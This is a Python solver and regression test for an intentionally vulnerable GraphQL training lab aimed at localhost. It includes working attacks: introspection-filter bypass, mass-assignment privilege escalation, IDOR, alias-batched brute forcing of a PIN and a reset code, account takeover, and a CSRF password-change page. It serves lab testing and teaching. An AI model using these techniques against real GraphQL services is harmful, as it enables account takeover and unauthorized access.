#!/usr/bin/env python3
"""Solves every challenge of the GraphQL lab the intended way, over HTTP only.

    python3 labs/graphql/tests/solve.py                 # all eleven
    python3 labs/graphql/tests/solve.py door csrf       # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import json
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "graphql"
APP = os.environ.get("GRAPHQL_APP_URL", "http://127.0.0.1:8400")
EXPLOIT = os.environ.get("GRAPHQL_EXPLOIT_URL", "http://localhost:8401")
URLS = [APP, EXPLOIT]

SITE, ARCHIVE, STUDIO = "/graphql", "/archive/graphql", "/studio/graphql"
PASSWORD = "Sunday-2026x"
JSON = {"Accept": "application/json"}
web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def ask(api, query, variables=None, client=None):
    """Sends one GraphQL request. Returns the whole answer: {"data": ..., "errors": [...]}."""
    reply = (client or web).request("POST", api, json_body={"query": query, "variables": variables})
    need(reply.text.startswith("{") or reply.text.startswith("["), "%s answered %d: %s" % (api, reply.status, reply.text[:200]))
    return reply.json()


def errors(answer):
    return " | ".join(error["message"] for error in answer.get("errors", []))


def gid(kind, number):
    return base64.b64encode(("%s:%d" % (kind, number)).encode()).decode()


def member(role=None):
    """A new listener of our own, signed in. Returns the client and the listener's global id."""
    client = Client(APP)
    extra = ", role: %s" % role if role else ""
    name = "solver_%06x" % (int(time.time() * 1000000) & 0xFFFFFF)
    answer = ask(SITE, 'mutation { register(input: {username: "%s", password: "%s"%s}) { listener { id role } } }' % (name, PASSWORD, extra), client=client)
    need("errors" not in answer, "could not register: %s" % errors(answer))
    return client, answer["data"]["register"]["listener"]


# 1 ---------------------------------------------------------------------------------------
def schema():
    """Introspection is on: ask the API what it has, and call what the site never calls."""
    names = [field["name"] for field in ask(SITE, "{ __schema { queryType { fields { name } } } }")["data"]["__schema"]["queryType"]["fields"]]
    script = web.get("/assets/app.js").text
    unused = [name for name in names if not re.search(r"\b%s\b" % name, script)]
    need("greenRoom" in unused, "greenRoom should be a field the site does not use: %r" % unused)
    return one_flag(json.dumps(ask(SITE, "{ greenRoom { notice updated } }")), "schema")


# 2 ---------------------------------------------------------------------------------------
def fields():
    """A type has more fields than the page asks for."""
    names = [field["name"] for field in ask(SITE, '{ __type(name: "Presenter") { fields { name } } }')["data"]["__type"]["fields"]]
    need("keyFob" in names and "mobile" in names, "Presenter should have fields the page does not show: %r" % names)
    need(not FLAG_RE.search(json.dumps(ask(SITE, "{ presenters { name bio show { id title } } }"))), "the page's own query should be plain")
    return one_flag(json.dumps(ask(SITE, "{ presenters { name keyFob } }")), "fields")


# 3 ---------------------------------------------------------------------------------------
def episode():
    """Episodes are numbered in a row, and episode(number:) does not ask whether one has gone out."""
    listed = set()
    for show in ask(SITE, "{ shows { episodes { number } } }")["data"]["shows"]:
        listed.update(item["number"] for item in show["episodes"])
    missing = [number for number in range(min(listed), max(listed)) if number not in listed]
    need(missing == [43], "expected one gap in the numbers, found %r" % missing)
    answer = ask(SITE, "query($n: Int!) { episode(number: $n) { title published notes } }", {"n": missing[0]})
    need(answer["data"]["episode"]["published"] is False, "the missing episode should be unpublished")
    return one_flag(json.dumps(answer), "episode")


# 4 ---------------------------------------------------------------------------------------
def typed():
    """The archive refuses any request that says __schema. __type is another way to ask."""
    blocked = web.request("POST", ARCHIVE, json_body={"query": "{ __schema { queryType { name } } }"})
    need(blocked.status == 403, "__schema should be refused, got %d" % blocked.status)
    names = [field["name"] for field in ask(ARCHIVE, '{ __type(name: "Query") { fields { name } } }')["data"]["__type"]["fields"]]
    need("withdrawnTapes" in names, "the archive should have a field the page does not use: %r" % names)
    # the filter reads the text of the request, so the same word escaped in JSON gets through as well
    escaped = web.request("POST", ARCHIVE, data=b'{"query": "{ \\u005f\\u005fschema { queryType { name } } }"}', headers={"Content-Type": "application/json"})
    need(escaped.status == 200 and '"Query"' in escaped.text, "the escaped word should pass the filter: %s" % escaped.text[:120])
    return one_flag(json.dumps(ask(ARCHIVE, "{ withdrawnTapes { label year reason } }")), "typed")


# 5 ---------------------------------------------------------------------------------------
def suggest():
    """Introspection is really off in the studio, but a misspelt field is corrected in the error."""
    for query in ("{ __schema { queryType { name } } }", '{ __type(name: "Query") { name } }'):
        need("introspection is not allowed" in errors(ask(STUDIO, query)), "the studio should refuse introspection")
    hint = errors(ask(STUDIO, "{ secret }"))
    need('Did you mean "secrets"' in hint, "a near miss should be corrected: %s" % hint)
    need("must have a sub selection" in errors(ask(STUDIO, "{ secrets }")), "the error should say the field has fields of its own")
    need('Did you mean "name"' in errors(ask(STUDIO, "{ secrets { nam } }")), "field names should be corrected too")
    need('Did you mean "value"' in errors(ask(STUDIO, "{ secrets { valu } }")), "field names should be corrected too")
    return one_flag(json.dumps(ask(STUDIO, "{ secrets { name value } }")), "suggest")


# 6 ---------------------------------------------------------------------------------------
def register():
    """The input object of register takes a role, and the server stores what it is given."""
    plain, _ = member()
    need("Producers only" in errors(ask(SITE, "{ runningOrder }", client=plain)), "a listener should not see the running order")
    names = [field["name"] for field in ask(SITE, '{ __type(name: "RegisterInput") { inputFields { name } } }')["data"]["__type"]["inputFields"]]
    need("role" in names, "RegisterInput should take a role: %r" % names)
    producer, card = member("PRODUCER")
    need(card["role"] == "PRODUCER", "the role was not stored")
    return one_flag(json.dumps(ask(SITE, "{ runningOrder }", client=producer)), "register")


# 7 ---------------------------------------------------------------------------------------
def node():
    """listener(id:) checks whose card it is. node(id:) reaches the same card and checks nothing."""
    me, card = member()
    wall = ask(SITE, "{ dedications { from { id username role } } }")["data"]["dedications"]
    quill = next(entry["from"]["id"] for entry in wall if entry["from"]["username"] == "quill")
    need(base64.b64decode(quill).decode() == "Listener:2", "ids should be the type and a number in base64")
    need("Not authorized" in errors(ask(SITE, "query($id: ID!) { listener(id: $id) { cardNote } }", {"id": quill}, me)), "listener(id:) should refuse somebody else's card")
    mine = ask(SITE, "query($id: ID!) { listener(id: $id) { username } }", {"id": card["id"]}, me)
    need("errors" not in mine, "listener(id:) should show my own card")
    answer = ask(SITE, "query($id: ID!) { node(id: $id) { ... on Listener { username cardNote } } }", {"id": quill})
    return one_flag(json.dumps(answer), "node")


# 8 ---------------------------------------------------------------------------------------
def aliases(template, start, stop):
    """One document with the same field many times, each under its own name: a0000, a0001..."""
    return " ".join("a%04d: %s" % (number, template % number) for number in range(start, stop))


def patient(api, query, variables=None, client=None):
    """Sends a request and, if the keypad says to wait, waits and sends it again."""
    for _ in range(3):
        answer = ask(api, query, variables, client)
        wait = re.search(r"Try again in (\d+) seconds", errors(answer))
        if not wait:
            return answer
        time.sleep(int(wait.group(1)) + 1)
    raise AssertionError("the keypad never let another try through")


def door():
    """Five tries a minute, and a try is a request. One request can press the keypad ten thousand times."""
    wrong = patient(STUDIO, 'mutation { openDoor(pin: "x") { open note } }')
    need(wrong["data"]["openDoor"]["open"] is False, "a wrong PIN should not open the door")
    for start in (0, 5000):
        answer = patient(STUDIO, "mutation { %s }" % aliases('openDoor(pin: "%04d") { open note }', start, start + 5000))
        need("errors" not in answer, "the keypad refused the request: %s" % errors(answer)[:200])
        opened = [result for result in answer["data"].values() if result["open"]]
        if opened:
            need(len(opened) == 1, "one PIN should open the door")
            return one_flag(opened[0]["note"], "door")
    raise AssertionError("no PIN opened the door")


# 9 ---------------------------------------------------------------------------------------
def takeover():
    """updateListener takes an id and never asks whose it is: set Hester's password and read her inbox."""
    me, card = member()
    wall = ask(SITE, "{ dedications { from { id username role } } }")["data"]["dedications"]
    ids = {entry["from"]["username"]: entry["from"]["id"] for entry in wall}
    change = "mutation($id: ID!, $password: String!) { updateListener(id: $id, input: {password: $password}) { username } }"
    need("Sign in" in errors(ask(SITE, change, {"id": ids["hester"], "password": PASSWORD})), "updateListener should want a session")
    need("own session" in errors(ask(SITE, change, {"id": ids["quill"], "password": PASSWORD}, me)), "producers should be protected")
    answer = ask(SITE, change, {"id": ids["hester"], "password": PASSWORD}, me)
    need("errors" not in answer and answer["data"]["updateListener"]["username"] == "hester", "the change was refused: %s" % errors(answer))
    hester = Client(APP)
    need("errors" not in ask(SITE, 'mutation { login(username: "hester", password: "%s") { token } }' % PASSWORD, client=hester), "Hester's new password does not work")
    return one_flag(json.dumps(ask(SITE, "{ inbox { subject body } }", client=hester)), "takeover")


# 10 --------------------------------------------------------------------------------------
def csrf():
    """/graphql runs a mutation that arrives in the address, and a link is all it takes to send one from Dolores's browser."""
    password = "Sunday-%06x" % (int(time.time() * 1000) & 0xFFFFFF)
    form = web.post(SITE, {"query": "{ onAir { title } }"})
    need(form.status == 415, "a form should be refused, got %d" % form.status)
    by_get = web.get(SITE, {"query": "{ onAir { title } }"})
    need(by_get.status == 200 and "onAir" in by_get.text, "a query in the address should be answered")
    need("Sign in" in web.get(SITE, {"query": 'mutation { changePassword(newPassword: "%s") }' % password}).text, "a mutation in the address should be run, and refused only for lack of a session")

    server = Client(EXPLOIT)
    link = APP + SITE + "?query=" + urllib.parse.quote('mutation { changePassword(newPassword: "%s") }' % password, safe="")
    page = "<!doctype html><title>A dedication for Sunday</title><script>location = %s</script>" % json.dumps(link)
    need(server.post("/_/save", {"path": "/dedication", "body": page, "headers": "Content-Type: text/html; charset=utf-8"}, headers=JSON).json().get("ok"), "the page was not stored")
    need(server.post("/_/deliver", {"victim": "dolores", "path": "/dedication"}, headers=JSON).json().get("ok"), "could not send Dolores the link")
    dolores = Client(APP)
    deadline = time.monotonic() + 60
    while time.monotonic() < deadline:
        if "errors" not in ask(SITE, 'mutation { login(username: "dolores", password: "%s") { token } }' % password, client=dolores):
            return one_flag(json.dumps(ask(SITE, "{ inbox { subject body } }", client=dolores)), "csrf")
        time.sleep(1)
    raise AssertionError("Dolores's password never changed")


# 11 --------------------------------------------------------------------------------------
def transmitter():
    """The studio tells nothing, corrects everything, counts requests and guards one door of two."""
    staff = Client(APP)
    need('Did you mean "forgotPassword"' in errors(ask(STUDIO, "mutation { forgetPassword }")), "the mutation's name should be corrected")
    need("username" in errors(ask(STUDIO, "mutation { forgotPassword }")), "the error should name the missing argument")
    need("code" in errors(ask(STUDIO, "mutation { resetPassword { ok } }")), "the error should name the missing arguments")
    need("transmitter site" in errors(ask(STUDIO, 'mutation { forgotPassword(username: "tomas") }')), "the engineer should not get a code by text")
    need(ask(STUDIO, 'mutation { forgotPassword(username: "ines") }')["data"]["forgotPassword"] is True, "no code was sent")

    reset = "mutation($password: String!) { %s }"
    for start in (0, 5000):
        fields_ = aliases('resetPassword(username: "ines", code: "%04d", newPassword: $password) { ok }', start, start + 5000)
        answer = ask(STUDIO, reset % fields_, {"password": PASSWORD})
        need("errors" not in answer, "the reset was refused: %s" % errors(answer)[:200])
        if any(result["ok"] for result in answer["data"].values()):
            break
    else:
        raise AssertionError("no code was right")

    signed = ask(STUDIO, 'mutation { login(username: "ines", password: "%s") { staff { name role } } }' % PASSWORD, client=staff)
    need("errors" not in signed and signed["data"]["login"]["staff"]["role"] == "MANAGER", "could not sign in as the manager: %s" % errors(signed))
    need("Engineers only" in errors(ask(STUDIO, "{ transmitter { key } }", client=staff)), "the manager should be refused at the front door")
    need('Did you mean "transmitter"' in errors(ask(STUDIO, "{ station { transmiter } }", client=staff)), "the station should have a transmitter of its own")
    return one_flag(json.dumps(ask(STUDIO, "{ station { transmitter { site key } } }", client=staff)), "transmitter")


CHALLENGES = [
    ("schema", schema), ("fields", fields), ("episode", episode), ("typed", typed), ("suggest", suggest), ("register", register),
    ("node", node), ("door", door), ("takeover", takeover), ("csrf", csrf), ("transmitter", transmitter),
]


# What must NOT work: nothing guarded opens for a visitor, and no API answers for another.
def isolation():
    problems = []
    guest = Client(APP)
    for path in ("/", "/presenters", "/club", "/archive", "/studio", "/console", "/about", "/assets/app.js", "/show?id=U2hvdzo0", "/episode?n=43"):
        if FLAG_RE.search(guest.get(path).text):
            problems.append("%s shows a flag in its own HTML" % path)
    for path in ("/lib/bootstrap.php", "/lib/api-studio.php", "/docker/seed.php", "/victims.php"):
        reply = guest.get(path)
        if reply.status == 200 and ("declare(" in reply.text or "flags" in reply.text):
            problems.append("%s is served" % path)
    for api, query, expected in (
            (SITE, "{ inbox { body } }", "Sign in"), (SITE, "{ runningOrder }", "Sign in"), (SITE, '{ listener(id: "%s") { cardNote } }' % gid("Listener", 2), "Sign in"),
            (SITE, '{ node(id: "%s") { ... on Episode { notes } } }' % gid("Episode", 13), None), (SITE, '{ node(id: "%s") { id } }' % gid("Staff", 1), None),
            (STUDIO, "{ staff { username } }", "Sign in"), (STUDIO, "{ transmitter { key } }", "Sign in"), (STUDIO, "{ station { transmitter { key } } }", "Sign in"),
            (ARCHIVE, "{ greenRoom { notice } }", "Cannot query field"), (ARCHIVE, "{ secrets { value } }", "Cannot query field"), (SITE, "{ secrets { value } }", "Cannot query field"),
            (SITE, "{ withdrawnTapes { reason } }", "Cannot query field"), (STUDIO, "{ greenRoom { notice } }", "Cannot query field")):
        answer = ask(api, query, client=guest)
        if FLAG_RE.search(json.dumps(answer)) or (expected and expected not in errors(answer)):
            problems.append("%s %s answered %s" % (api, query, json.dumps(answer)[:120]))
    plain, _ = member()
    for query, expected in (("{ runningOrder }", "Producers only"), ('mutation { updateListener(id: "%s", input: {password: "%s"}) { username } }' % (gid("Listener", 3), PASSWORD), "own session")):
        answer = ask(SITE, query, client=plain)
        if expected not in errors(answer) or FLAG_RE.search(json.dumps(answer)):
            problems.append("a listener got through with %s" % query[:60])
    if FLAG_RE.search(json.dumps(ask(SITE, "{ inbox { body } me { cardNote } }", client=plain))):
        problems.append("a new listener starts with a flag")
    for method, api in (("GET", ARCHIVE + "?query=%7Byears%7D"), ("GET", STUDIO + "?query=%7Bstation%7Bname%7D%7D")):
        if guest.request(method, api).status != 405:
            problems.append("%s answers a query in the address" % api.split("?")[0])
    if guest.get("/club/visit", {"who": "dolores", "pass": "0" * 64}).status != 404:
        problems.append("the visitors' sign-in link opens without its pass")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
